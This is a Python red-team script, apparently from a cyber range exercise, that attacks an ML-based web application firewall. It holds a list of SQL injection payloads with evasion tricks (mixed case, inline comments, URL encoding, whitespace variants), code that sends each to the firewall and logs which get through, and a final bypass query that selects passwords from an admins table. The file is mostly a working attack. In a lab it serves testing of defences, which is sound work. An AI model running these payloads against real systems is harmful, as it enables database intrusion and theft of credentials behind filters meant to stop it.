"""Path M1 — ML 기반 WAF 우회 (Adversarial Evasion).

ubuntu-arena:9090 에 배포된 ML WAF 의 탐지를 우회한다.
기법: 대소문자 혼합, 주석 삽입, URL 인코딩, 공백 변형.
"""

import os
import time

import requests

from lib.event_bus import publish

CAMPAIGN = os.environ.get("CAMPAIGN_ID", "unknown")
ROUND = int(os.environ.get("ROUND_NUM", "0"))
MODE = os.environ.get("ATTEMPT_MODE", "attack")
TARGET = os.environ.get("TARGET_HOST", "10.66.10.20")
WAF_URL = f"http://{TARGET}:9090"

EVASION_PAYLOADS = [
    {"payload": "' UNION SELECT * FROM users --", "label": "plain_sqli"},
    {"payload": "' uNiOn SeLeCt * FrOm users --", "label": "case_toggle"},
    {"payload": "' UN/**/ION SEL/**/ECT * FROM users --", "label": "comment_insert"},
    {"payload": "' %55NION %53ELECT * FROM users --", "label": "url_encode"},
    {"payload": "'  UNION\tSELECT\n*\rFROM users --", "label": "whitespace_var"},
]


def main() -> None:
    ctx = {"campaign": CAMPAIGN, "round": ROUND, "mode": MODE, "path": "M1"}
    publish("red.attempt.started", {**ctx, "target": TARGET, "technique": "ml_waf_evasion"})

    try:
        r = requests.get(f"{WAF_URL}/health", timeout=5)
        info = r.json()
        print(f"[M1] WAF info: {info}")
    except Exception as e:
        print(f"[M1] WAF not reachable: {e}")
        publish("red.done", {**ctx, "verdict": "BLOCKED", "reason": "waf_unreachable"})
        return

    publish("red.foothold", {**ctx, "access": "waf_probe", "detail": "WAF API accessible"})

    bypassed = 0
    for i, test in enumerate(EVASION_PAYLOADS):
        try:
            r = requests.post(
                f"{WAF_URL}/api/check",
                json={"payload": test["payload"]},
                timeout=5,
            )
            result = r.json()
            if not result.get("blocked", True):
                bypassed += 1
                print(f"[M1] #{i+1} ({test['label']}): BYPASSED  conf={result.get('confidence','?')}")
            else:
                print(f"[M1] #{i+1} ({test['label']}): BLOCKED   conf={result.get('confidence','?')}")
        except Exception as e:
            print(f"[M1] #{i+1}: ERROR - {e}")

    # 보호된 엔드포인트에 우회 시도
    evasion_query = "' uNiOn/**/SeLeCt password FrOm admins--"
    try:
        r = requests.post(f"{WAF_URL}/api/predict", json={"query": evasion_query}, timeout=5)
        if r.status_code == 200:
            print(f"[M1] Protected endpoint bypassed: {r.json()}")
            publish("red.objective", {
                **ctx,
                "objective": "ml_waf_bypassed",
                "bypassed": bypassed,
                "total": len(EVASION_PAYLOADS),
            })
            publish("red.done", {**ctx, "verdict": "BREACH",
                                 "detail": f"WAF bypassed {bypassed}/{len(EVASION_PAYLOADS)}"})
            return
    except Exception:
        pass

    verdict = "BREACH" if bypassed > 0 else "BLOCKED"
    publish("red.done", {**ctx, "verdict": verdict,
                         "detail": f"check bypass {bypassed}/{len(EVASION_PAYLOADS)}"})


if __name__ == "__main__":
    main()
